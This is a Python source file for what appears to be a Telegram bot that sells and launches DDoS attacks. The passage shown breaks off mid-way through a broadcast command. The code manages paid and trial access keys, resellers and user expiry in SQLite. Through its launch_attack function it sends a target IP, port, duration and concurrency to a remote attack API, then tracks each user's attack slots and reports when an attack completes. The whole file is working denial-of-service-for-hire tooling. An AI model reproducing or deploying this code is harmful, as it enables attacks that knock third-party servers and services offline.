import asyncio
import logging
import sqlite3
import os
import re
import uuid
import random
import string
from datetime import datetime, timedelta, timezone
from typing import Dict, Optional, List
import requests
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
from functools import wraps
from io import BytesIO

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============= CONFIGURATION =============
BOT_TOKEN = os.getenv("BOT_TOKEN")
API_URL = os.getenv("API_URL")
API_KEY = os.getenv("API_KEY")
OWNER_ID = int(os.getenv("OWNER_ID", "0"))

# Attack Configuration
MAX_CONCURRENT_ATTACKS_PER_USER = int(os.getenv("MAX_CONCURRENT_ATTACKS_PER_USER", "3"))
MAX_TOTAL_CONCURRENT_ATTACKS = int(os.getenv("MAX_TOTAL_CONCURRENT_ATTACKS", "10"))
MAX_ATTACK_DURATION = int(os.getenv("MAX_ATTACK_DURATION", "180"))
MIN_ATTACK_DURATION = int(os.getenv("MIN_ATTACK_DURATION", "10"))

# Trial Configuration
TRIAL_DURATION_HOURS = int(os.getenv("TRIAL_DURATION_HOURS", "6"))
MAX_TRIAL_KEYS_PER_COMMAND = int(os.getenv("MAX_TRIAL_KEYS_PER_COMMAND", "10"))

# Blocked ports
BLOCKED_PORTS = {8700, 20000, 443, 17500, 9031, 20002, 20001}
MIN_PORT = 1
MAX_PORT = 65535

# Global variables
active_attacks = {}
user_active_attacks = {}
UTC = timezone.utc

def get_current_time():
    """Get current UTC time with timezone"""
    return datetime.now(UTC)

def make_aware(dt):
    """Convert naive datetime to timezone-aware UTC datetime"""
    if dt is None:
        return None
    if isinstance(dt, str):
        dt = datetime.fromisoformat(dt)
    if dt.tzinfo is None:
        return dt.replace(tzinfo=UTC)
    return dt

def generate_key(length: int = 16) -> str:
    """Generate a random key"""
    characters = string.ascii_uppercase + string.digits
    return ''.join(random.choices(characters, k=length))

def format_attack_slots(current_attacks: int, max_attacks: int = None) -> str:
    """Format attack slots display"""
    if max_attacks is None:
        max_attacks = MAX_CONCURRENT_ATTACKS_PER_USER
    
    slots = []
    for i in range(max_attacks):
        if i < current_attacks:
            slots.append("🔴 BUSY")
        else:
            slots.append("🟢 FREE")
    
    slot_display = ""
    for i, slot in enumerate(slots, 1):
        slot_display += f"   Slot {i}: {slot}\n"
    
    return slot_display

def get_user_active_attack_count(user_id: int) -> int:
    """Get user's active attack count"""
    count = 0
    for attack_id, attack_info in active_attacks.items():
        if attack_info.get('user_id') == user_id:
            count += 1
    return count

def get_total_active_attacks() -> int:
    """Get total active attacks globally"""
    return len(active_attacks)

def get_blocked_ports_list() -> str:
    return ", ".join(str(port) for port in sorted(BLOCKED_PORTS))

def is_port_blocked(port: int) -> bool:
    return port in BLOCKED_PORTS

# ============= SQLite Database =============
class HostedBotDB:
    def __init__(self, db_path: str):
        self.db_path = db_path
        self.init_db()
    
    def get_connection(self):
        return sqlite3.connect(self.db_path)
    
    def init_db(self):
        conn = self.get_connection()
        cursor = conn.cursor()
        
        # Users table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                approved INTEGER DEFAULT 0,
                approved_at TEXT,
                expires_at TEXT,
                total_attacks INTEGER DEFAULT 0,
                created_at TEXT,
                is_banned INTEGER DEFAULT 0,
                is_reseller INTEGER DEFAULT 0,
                redeemed_key TEXT,
                key_used_at TEXT,
                can_use_personal INTEGER DEFAULT 0,
                is_trial INTEGER DEFAULT 0
            )
        ''')
        
        # Attacks table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS attacks (
                id TEXT PRIMARY KEY,
                user_id INTEGER,
                ip TEXT,
                port INTEGER,
                duration INTEGER,
                status TEXT,
                response TEXT,
                timestamp TEXT,
                attack_id TEXT
            )
        ''')
        
        # Keys table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS keys (
                key TEXT PRIMARY KEY,
                type TEXT,
                days INTEGER,
                hours INTEGER,
                created_by INTEGER,
                created_by_name TEXT,
                created_at TEXT,
                expires_at TEXT,
                is_redeemed INTEGER DEFAULT 0,
                redeemed_by INTEGER,
                redeemed_by_name TEXT,
                redeemed_at TEXT,
                is_trial INTEGER DEFAULT 0
            )
        ''')
        
        # Resellers table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS resellers (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                created_by INTEGER,
                created_at TEXT,
                total_approved INTEGER DEFAULT 0,
                total_keys_generated INTEGER DEFAULT 0
            )
        ''')
        
        # Allowed groups table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS allowed_groups (
                group_id INTEGER PRIMARY KEY,
                group_name TEXT,
                added_by INTEGER,
                added_at TEXT
            )
        ''')
        
        # Broadcast history table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS broadcast_history (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                message TEXT,
                sent_by INTEGER,
                sent_by_name TEXT,
                success_count INTEGER,
                fail_count INTEGER,
                total_recipients INTEGER,
                timestamp TEXT
            )
        ''')
        
        conn.commit()
        conn.close()
        logger.info(f"Database initialized at {self.db_path}")
    
    # ===== User Methods =====
    def get_user(self, user_id: int) -> Optional[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        row = cursor.fetchone()
        conn.close()
        
        if row:
            columns = [desc[0] for desc in cursor.description]
            return dict(zip(columns, row))
        return None
    
    def create_user(self, user_id: int, username: str = None) -> Dict:
        existing = self.get_user(user_id)
        if existing:
            return existing
        
        current_time = get_current_time().isoformat()
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO users (user_id, username, created_at, approved, is_banned, is_reseller, can_use_personal)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (user_id, username, current_time, 0, 0, 0, 0))
        conn.commit()
        conn.close()
        
        logger.info(f"Created new user: {user_id}")
        return self.get_user(user_id)
    
    def approve_user(self, user_id: int, days: int, approved_by: int = None, key: str = None, is_trial: bool = False) -> bool:
        try:
            current_time = get_current_time()
            expires_at = current_time + timedelta(days=days)
            
            user = self.get_user(user_id)
            if not user:
                self.create_user(user_id)
            
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute('''
                UPDATE users 
                SET approved = 1, approved_at = ?, expires_at = ?, is_trial = ?, redeemed_key = ?
                WHERE user_id = ?
            ''', (current_time.isoformat(), expires_at.isoformat(), 1 if is_trial else 0, key, user_id))
            conn.commit()
            conn.close()
            
            logger.info(f"User {user_id} approved for {days} days")
            return True
        except Exception as e:
            logger.error(f"Error approving user: {e}")
            return False
    
    def disapprove_user(self, user_id: int) -> bool:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute('''
            UPDATE users SET approved = 0, expires_at = NULL WHERE user_id = ?
        ''', (user_id,))
        conn.commit()
        conn.close()
        return cursor.rowcount > 0
    
    def log_attack(self, user_id: int, ip: str, port: int, duration: int, status: str, response: str = None):
        attack_id = str(uuid.uuid4())
        current_time = get_current_time().isoformat()
        
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO attacks (id, user_id, ip, port, duration, status, response, timestamp)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (attack_id, user_id, ip, port, duration, status, response[:500] if response else None, current_time))
        
        cursor.execute('UPDATE users SET total_attacks = total_attacks + 1 WHERE user_id = ?', (user_id,))
        conn.commit()
        conn.close()
        
        return attack_id
    
    def get_user_attack_stats(self, user_id: int) -> Dict:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT COUNT(*) FROM attacks WHERE user_id = ? AND status = 'success'", (user_id,))
        successful = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM attacks WHERE user_id = ? AND status = 'failed'", (user_id,))
        failed = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM attacks WHERE user_id = ?", (user_id,))
        total = cursor.fetchone()[0]
        conn.close()
        
        return {"successful": successful, "failed": failed, "total": total}
    
    def get_all_users(self) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM users")
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        return [dict(zip(columns, row)) for row in rows]
    
    def get_approved_users(self) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM users WHERE approved = 1 AND is_banned = 0")
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        return [dict(zip(columns, row)) for row in rows]
    
    def check_and_revoke_expired_users(self) -> int:
        try:
            current_time = get_current_time()
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute('''
                SELECT user_id FROM users 
                WHERE approved = 1 AND expires_at IS NOT NULL AND expires_at < ?
            ''', (current_time.isoformat(),))
            expired_users = cursor.fetchall()
            
            revoked_count = 0
            for user in expired_users:
                self.disapprove_user(user[0])
                revoked_count += 1
                logger.info(f"User {user[0]} automatically revoked due to expiry")
            
            conn.close()
            return revoked_count
        except Exception as e:
            logger.error(f"Error checking expired users: {e}")
            return 0
    
    # ===== Key Methods =====
    def create_trial_key(self, hours: int = 6, created_by: int = None, created_by_name: str = None) -> Optional[str]:
        key = f"TRIAL_{generate_key(8)}"
        current_time = get_current_time()
        expires_at = current_time + timedelta(hours=hours)
        
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO keys (key, type, hours, created_by, created_by_name, created_at, expires_at, is_trial)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (key, "trial", hours, created_by, created_by_name, current_time.isoformat(), expires_at.isoformat(), 1))
        conn.commit()
        conn.close()
        
        return key
    
    def create_multiple_trial_keys(self, count: int, hours: int = 6, created_by: int = None, created_by_name: str = None) -> List[str]:
        keys = []
        for _ in range(min(count, MAX_TRIAL_KEYS_PER_COMMAND)):
            key = self.create_trial_key(hours, created_by, created_by_name)
            if key:
                keys.append(key)
        return keys
    
    def create_key(self, days: int, created_by: int, created_by_name: str = None) -> Optional[str]:
        key = generate_key()
        current_time = get_current_time()
        expires_at = current_time + timedelta(days=days)
        
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO keys (key, type, days, created_by, created_by_name, created_at, expires_at, is_trial)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (key, "paid", days, created_by, created_by_name, current_time.isoformat(), expires_at.isoformat(), 0))
        conn.commit()
        conn.close()
        
        return key
    
    def delete_key(self, key: str) -> bool:
        try:
            # First revoke user access if key was used
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("SELECT redeemed_by FROM keys WHERE key = ?", (key,))
            result = cursor.fetchone()
            if result and result[0]:
                self.disapprove_user(result[0])
            
            cursor.execute("DELETE FROM keys WHERE key = ?", (key,))
            conn.commit()
            conn.close()
            logger.info(f"Key deleted: {key}")
            return True
        except Exception as e:
            logger.error(f"Error deleting key: {e}")
            return False
    
    def delete_expired_keys(self) -> int:
        try:
            current_time = get_current_time()
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("DELETE FROM keys WHERE expires_at < ?", (current_time.isoformat(),))
            deleted = cursor.rowcount
            conn.commit()
            conn.close()
            if deleted > 0:
                logger.info(f"Deleted {deleted} expired keys")
            return deleted
        except Exception as e:
            logger.error(f"Error deleting expired keys: {e}")
            return 0
    
    def redeem_key(self, key: str, user_id: int, username: str = None) -> Dict:
        try:
            current_time = get_current_time()
            logger.info(f"Redeeming key: {key} for user: {user_id}")
            
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM keys WHERE key = ?", (key,))
            key_data = cursor.fetchone()
            
            if not key_data:
                return {"success": False, "error": "❌ Invalid key! Please check the key and try again."}
            
            columns = [desc[0] for desc in cursor.description]
            key_dict = dict(zip(columns, key_data))
            
            if key_dict.get('is_redeemed'):
                return {"success": False, "error": "❌ Key already used! Please contact administrator for new key."}
            
            expires_at = make_aware(key_dict.get('expires_at'))
            if expires_at and expires_at <= current_time:
                return {"success": False, "error": f"❌ Key has expired!"}
            
            is_trial = key_dict.get('is_trial', 0)
            if is_trial:
                days = TRIAL_DURATION_HOURS / 24
            else:
                days = key_dict.get('days', 0)
            
            user = self.get_user(user_id)
            if not user:
                self.create_user(user_id, username)
            
            if user and user.get('approved'):
                user_expires_at = user.get('expires_at')
                if user_expires_at:
                    user_expires_at = make_aware(user_expires_at)
                    if user_expires_at > current_time:
                        days_left = (user_expires_at - current_time).days
                        return {"success": False, "error": f"❌ Your account is already active! Expires in {days_left} days."}
            
            self.approve_user(user_id, days, key_dict.get('created_by'), key, bool(is_trial))
            
            cursor.execute('''
                UPDATE keys SET is_redeemed = 1, redeemed_by = ?, redeemed_by_name = ?, redeemed_at = ?
                WHERE key = ?
            ''', (user_id, username, current_time.isoformat(), key))
            conn.commit()
            conn.close()
            
            if not is_trial and self.is_reseller(key_dict.get('created_by')):
                self.increment_reseller_approved(key_dict.get('created_by'))
            
            return {
                "success": True,
                "days": days,
                "created_by": key_dict.get('created_by_name', key_dict.get('created_by')),
                "is_trial": bool(is_trial),
                "hours": TRIAL_DURATION_HOURS if is_trial else None
            }
        except Exception as e:
            logger.error(f"Error redeeming key: {e}")
            return {"success": False, "error": f"❌ System error: {str(e)}"}
    
    def get_keys(self, created_by: int = None, show_all: bool = False, include_trial: bool = True) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        
        if show_all:
            query = "SELECT * FROM keys ORDER BY created_at DESC"
            cursor.execute(query)
        elif created_by:
            query = "SELECT * FROM keys WHERE created_by = ? ORDER BY created_at DESC"
            cursor.execute(query, (created_by,))
        else:
            query = "SELECT * FROM keys ORDER BY created_at DESC"
            cursor.execute(query)
        
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        
        keys = []
        for row in rows:
            key_dict = dict(zip(columns, row))
            keys.append(key_dict)
        
        if not include_trial:
            keys = [k for k in keys if not k.get('is_trial')]
        
        return keys
    
    def get_key_stats(self) -> Dict:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT COUNT(*) FROM keys")
        total = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM keys WHERE is_redeemed = 1")
        redeemed = cursor.fetchone()[0]
        current_time = get_current_time().isoformat()
        cursor.execute("SELECT COUNT(*) FROM keys WHERE is_redeemed = 0 AND expires_at > ?", (current_time,))
        unused = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM keys WHERE is_redeemed = 0 AND expires_at <= ?", (current_time,))
        expired = cursor.fetchone()[0]
        cursor.execute("SELECT COUNT(*) FROM keys WHERE is_trial = 1")
        trial = cursor.fetchone()[0]
        conn.close()
        
        return {"total": total, "redeemed": redeemed, "unused": unused, "expired": expired, "trial": trial}
    
    # ===== Reseller Methods =====
    def add_reseller(self, user_id: int, username: str = None, created_by: int = None) -> bool:
        try:
            user = self.get_user(user_id)
            if not user:
                self.create_user(user_id, username)
            
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("UPDATE users SET is_reseller = 1 WHERE user_id = ?", (user_id,))
            
            current_time = get_current_time().isoformat()
            cursor.execute('''
                INSERT OR REPLACE INTO resellers (user_id, username, created_by, created_at)
                VALUES (?, ?, ?, ?)
            ''', (user_id, username, created_by, current_time))
            conn.commit()
            conn.close()
            
            logger.info(f"Added reseller: {user_id}")
            return True
        except Exception as e:
            logger.error(f"Error adding reseller: {e}")
            return False
    
    def remove_reseller(self, user_id: int) -> bool:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("UPDATE users SET is_reseller = 0 WHERE user_id = ?", (user_id,))
            cursor.execute("DELETE FROM resellers WHERE user_id = ?", (user_id,))
            conn.commit()
            conn.close()
            logger.info(f"Removed reseller: {user_id}")
            return True
        except Exception as e:
            logger.error(f"Error removing reseller: {e}")
            return False
    
    def get_resellers(self) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM resellers")
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        return [dict(zip(columns, row)) for row in rows]
    
    def is_reseller(self, user_id: int) -> bool:
        user = self.get_user(user_id)
        return user.get('is_reseller', 0) == 1 if user else False
    
    def increment_reseller_approved(self, reseller_id: int):
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("UPDATE resellers SET total_approved = total_approved + 1 WHERE user_id = ?", (reseller_id,))
        conn.commit()
        conn.close()
    
    def increment_reseller_keys(self, reseller_id: int):
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("UPDATE resellers SET total_keys_generated = total_keys_generated + 1 WHERE user_id = ?", (reseller_id,))
        conn.commit()
        conn.close()
    
    # ===== Personal User Methods =====
    def add_personal_user(self, user_id: int) -> bool:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("UPDATE users SET can_use_personal = 1 WHERE user_id = ?", (user_id,))
            conn.commit()
            conn.close()
            logger.info(f"Added personal user: {user_id}")
            return True
        except Exception as e:
            logger.error(f"Error adding personal user: {e}")
            return False
    
    def remove_personal_user(self, user_id: int) -> bool:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("UPDATE users SET can_use_personal = 0 WHERE user_id = ?", (user_id,))
            conn.commit()
            conn.close()
            logger.info(f"Removed personal user: {user_id}")
            return True
        except Exception as e:
            logger.error(f"Error removing personal user: {e}")
            return False
    
    def can_use_personal(self, user_id: int) -> bool:
        user = self.get_user(user_id)
        return user.get('can_use_personal', 0) == 1 if user else False
    
    def get_personal_users(self) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM users WHERE can_use_personal = 1")
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        return [dict(zip(columns, row)) for row in rows]
    
    # ===== Group Methods =====
    def add_allowed_group(self, group_id: int, group_name: str = None, added_by: int = None) -> bool:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            current_time = get_current_time().isoformat()
            cursor.execute('''
                INSERT OR REPLACE INTO allowed_groups (group_id, group_name, added_by, added_at)
                VALUES (?, ?, ?, ?)
            ''', (group_id, group_name, added_by, current_time))
            conn.commit()
            conn.close()
            logger.info(f"Added allowed group: {group_id}")
            return True
        except Exception as e:
            logger.error(f"Error adding allowed group: {e}")
            return False
    
    def remove_allowed_group(self, group_id: int) -> bool:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("DELETE FROM allowed_groups WHERE group_id = ?", (group_id,))
            conn.commit()
            conn.close()
            logger.info(f"Removed allowed group: {group_id}")
            return True
        except Exception as e:
            logger.error(f"Error removing allowed group: {e}")
            return False
    
    def get_allowed_groups(self) -> List[Dict]:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM allowed_groups")
        rows = cursor.fetchall()
        columns = [desc[0] for desc in cursor.description]
        conn.close()
        return [dict(zip(columns, row)) for row in rows]
    
    def is_group_allowed(self, group_id: int) -> bool:
        conn = self.get_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT 1 FROM allowed_groups WHERE group_id = ?", (group_id,))
        result = cursor.fetchone()
        conn.close()
        return result is not None
    
    # ===== Broadcast Methods =====
    def save_broadcast(self, message: str, sent_by: int, sent_by_name: str, success_count: int, fail_count: int):
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            current_time = get_current_time().isoformat()
            cursor.execute('''
                INSERT INTO broadcast_history (message, sent_by, sent_by_name, success_count, fail_count, total_recipients, timestamp)
                VALUES (?, ?, ?, ?, ?, ?, ?)
            ''', (message[:1000], sent_by, sent_by_name, success_count, fail_count, success_count + fail_count, current_time))
            conn.commit()
            conn.close()
            logger.info(f"Broadcast saved: sent by {sent_by}")
            return True
        except Exception as e:
            logger.error(f"Error saving broadcast: {e}")
            return False
    
    def get_broadcast_history(self, limit: int = 10) -> List[Dict]:
        try:
            conn = self.get_connection()
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM broadcast_history ORDER BY timestamp DESC LIMIT ?", (limit,))
            rows = cursor.fetchall()
            columns = [desc[0] for desc in cursor.description]
            conn.close()
            return [dict(zip(columns, row)) for row in rows]
        except Exception as e:
            logger.error(f"Error getting broadcast history: {e}")
            return []

# ============= API Functions =============
def check_api_health() -> Dict:
    try:
        response = requests.get(
            f"{API_URL}/api/v1/health",
            headers={"x-api-key": API_KEY, "Content-Type": "application/json"},
            timeout=10
        )
        if response.status_code == 200:
            return response.json()
        return {"status": "error", "error": f"HTTP {response.status_code}"}
    except Exception as e:
        logger.error(f"Health check error: {e}")
        return {"status": "error", "error": str(e)}

def check_running_attacks() -> Dict:
    try:
        response = requests.get(
            f"{API_URL}/api/active",
            headers={"Content-Type": "application/json"},
            timeout=10
        )
        if response.status_code == 200:
            return response.json()
        return {"success": False, "active_attacks": []}
    except Exception as e:
        logger.error(f"Running attacks error: {e}")
        return {"success": False, "active_attacks": []}

def launch_attack(ip: str, port: int, duration: int, concurrent: int = 1) -> Dict:
    try:
        if duration > MAX_ATTACK_DURATION:
            duration = MAX_ATTACK_DURATION
        
        url = f"{API_URL}/api/attack"
        params = {
            "api_key": API_KEY,
            "target": ip,
            "port": port,
            "time": duration,
            "concurrent": concurrent
        }
        
        logger.info(f"Launching attack: {ip}:{port} for {duration}s with concurrent={concurrent}")
        
        response = requests.get(url, params=params, timeout=15)
        
        if response.status_code == 200:
            try:
                data = response.json()
                return {
                    "success": True,
                    "attack": data.get("attack", {}),
                    "message": data.get("message", "Attack launched successfully"),
                    "attack_id": data.get("attack_id", str(uuid.uuid4()))
                }
            except:
                return {
                    "success": True,
                    "attack": {"id": str(uuid.uuid4()), "status": "started"},
                    "message": response.text or "Attack launched",
                    "attack_id": str(uuid.uuid4())
                }
        else:
            error_text = response.text if response.text else f"HTTP {response.status_code}"
            return {"success": False, "error": error_text}
    except Exception as e:
        logger.error(f"Attack launch error: {e}")
        return {"error": str(e), "success": False}

async def check_attack_completion(context: ContextTypes.DEFAULT_TYPE):
    try:
        current_time = get_current_time()
        attacks_to_remove = []
        
        for attack_id, attack_info in active_attacks.items():
            ends_at = attack_info.get('ends_at')
            if ends_at and current_time >= ends_at:
                user_id = attack_info.get('user_id')
                chat_id = attack_info.get('chat_id')
                message_id = attack_info.get('message_id')
                target = attack_info.get('target')
                port = attack_info.get('port')
                duration = attack_info.get('duration')
                attack_api_id = attack_info.get('attack_api_id')
                concurrent = attack_info.get('concurrent', 1)
                
                remaining_attacks = get_user_active_attack_count(user_id) - 1
                slot_display = format_attack_slots(remaining_attacks, MAX_CONCURRENT_ATTACKS_PER_USER)
                total_active = get_total_active_attacks() - 1
                
                completion_message = (
                    f"✨━━━━━━━━━━━━━━━━━━━━━━━✨\n"
                    f"     🎯 ATTACK COMPLETED 🎯\n"
                    f"✨━━━━━━━━━━━━━━━━━━━━━━━✨\n\n"
                    f"┌─────────────────────────┐\n"
                    f"│ ⚡ TARGET: {target}:{port}\n"
                    f"│ ⏱️ DURATION: {duration}s\n"
                    f"│ 🔄 CONCURRENT: {concurrent}\n"
                    f"│ 🆔 ID: {attack_api_id[:8] if attack_api_id else 'N/A'}...\n"
                    f"│ 🕐 FINISHED: {current_time.strftime('%H:%M:%S UTC')}\n"
                    f"└─────────────────────────┘\n\n"
                    f"📊 STATUS: ✅ COMPLETED SUCCESSFULLY\n\n"
                    f"🎮 YOUR SLOTS:\n{slot_display}\n"
                    f"🌍 GLOBAL ACTIVE: {total_active}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"💡 Use /attack to start new attack"
                )
                
                try:
                    if message_id:
                        try:
                            await context.bot.edit_message_text(
                                chat_id=chat_id,
                                message_id=message_id,
                                text=completion_message
                            )
                        except Exception as e:
                            logger.error(f"Failed to edit message: {e}")
                            await context.bot.send_message(chat_id=chat_id, text=completion_message)
                    else:
                        await context.bot.send_message(chat_id=chat_id, text=completion_message)
                except Exception as e:
                    logger.error(f"Failed to send completion message: {e}")
                
                attacks_to_remove.append(attack_id)
        
        for attack_id in attacks_to_remove:
            attack_info = active_attacks.get(attack_id)
            if attack_info:
                user_id = attack_info.get('user_id')
                if user_id in user_active_attacks:
                    user_active_attacks[user_id].discard(attack_id)
                    if len(user_active_attacks[user_id]) == 0:
                        del user_active_attacks[user_id]
            del active_attacks[attack_id]
            
    except Exception as e:
        logger.error(f"Error checking attack completion: {e}")

async def check_expired_users_task(context: ContextTypes.DEFAULT_TYPE):
    """Background task to check and revoke expired users"""
    while True:
        try:
            db = context.bot_data.get('db')
            if db:
                revoked = db.check_and_revoke_expired_users()
                if revoked > 0:
                    logger.info(f"Auto-revoked {revoked} expired users")
        except Exception as e:
            logger.error(f"Error checking expired users: {e}")
        await asyncio.sleep(3600)

async def delete_expired_keys_task(context: ContextTypes.DEFAULT_TYPE):
    """Background task to delete expired keys"""
    while True:
        try:
            db = context.bot_data.get('db')
            if db:
                deleted = db.delete_expired_keys()
                if deleted > 0:
                    logger.info(f"Auto-deleted {deleted} expired keys")
        except Exception as e:
            logger.error(f"Error in delete expired keys task: {e}")
        await asyncio.sleep(3600)

# ============= Authentication Decorators =============
def owner_required(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        user_id = update.effective_user.id
        if user_id != OWNER_ID:
            await update.message.reply_text("❌ You are not authorized to use this command.")
            return
        return await func(update, context, *args, **kwargs)
    return wrapper

def reseller_or_owner_required(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        user_id = update.effective_user.id
        db = context.bot_data.get('db')
        if user_id != OWNER_ID and not db.is_reseller(user_id):
            await update.message.reply_text("❌ You are not authorized to use this command. (Reseller or Owner only)")
            return
        return await func(update, context, *args, **kwargs)
    return wrapper

async def is_user_approved(user_id: int, db) -> bool:
    user = db.get_user(user_id)
    if not user:
        return False
    
    if not user.get("approved", False):
        return False
    
    expires_at = user.get("expires_at")
    if expires_at:
        expires_at = make_aware(expires_at)
        if expires_at < get_current_time():
            return False
    
    return True

# ============= Broadcast Commands =============
@owner_required
async def broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not context.args:
            await update.message.reply_text(
                "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
                "     BROADCAST COMMAND\n"
                "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
                "❌ Usage: /broadcast <message>\n\n"
                "Examples:\n"
                "├─🔹 /broadcast System maintenance at 2 AM\n"
                "├─🔹 /broadcast New features added!\n"
                "└─🔹 /broadcast Server will be down for 1 hour\n\n"
                "💡 Tips:\n"
                "├─• Use /broadcast_test to test first\n"
                "├─• Use /broadcast_status to see history\n"
                "└─• Message will be sent to ALL users\n\n"
                "⚠️ Use responsibly!"
            )
            return
        
        message = ' '.join(context.args)
        
        confirm_msg = await update.message.reply_text(
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
            f"     BROADCAST PREVIEW\n"
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
            f"📝 MESSAGE:\n"
            f"┌─────────────────────────┐\n"
            f"{message[:400]}\n"
            f"└─────────────────────────┘\n\n"
            f"⚠️ This will be sent to ALL users!\n\n"
            f"✅ Send? Reply with:\n"
            f"├─ /confirm_broadcast - YES\n"
            f"└─ /cancel_broadcast - NO\n\n"
            f"⏳ You have 60 seconds to decide..."
        )
        
        context.user_data['broadcast_message'] = message
        context.user_data['broadcast_chat_id'] = update.effective_chat.id
        context.user_data['broadcast_message_id'] = confirm_msg.message_id
        
        async def clear_broadcast_data():
            await asyncio.sleep(60)
            if 'broadcast_message' in context.user_data:
                del context.user_data['broadcast_message']
                await update.message.reply_text("⏰ Broadcast cancelled (timeout).")
        
        asyncio.create_task(clear_broadcast_data())
        
    except Exception as e:
        logger.error(f"Broadcast error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def confirm_broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if 'broadcast_message' not in context.user_data:
            await update.message.reply_text("❌ No pending broadcast found. Use /broadcast first.")
            return
        
        message = context.user_data['broadcast_message']
        db = context.bot_data.get('db')
        
        processing_msg = await update.message.reply_text(
            "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
            "     SENDING BROADCAST\n"
            "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
            "🔄 Fetching users...\n"
            "⏳ Please wait..."
        )
        
        all_users = db.get_all_users()
        total_users = len(all_users)
        
        if total_users == 0:
            await processing_msg.edit_text("❌ No users found to broadcast.")
            del context.user_data['broadcast_message']
            return
        
        admin_name = update.effective_user.first_name or update.effective_user.username
        current_time = get_current_time()
        
        broadcast_text = (
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
            f"     ANNOUNCEMENT\n"
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
            f"{message}\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 📅 {current_time.strftime('%Y-%m-%d %H:%M:%S UTC')}\n"
            f"│ 👑 From: Owner\n"
            f"└─────────────────────────┘\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        success_count = 0
        fail_count = 0
        
        await processing_msg.edit_text(
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
            f"     BROADCAST IN PROGRESS\n"
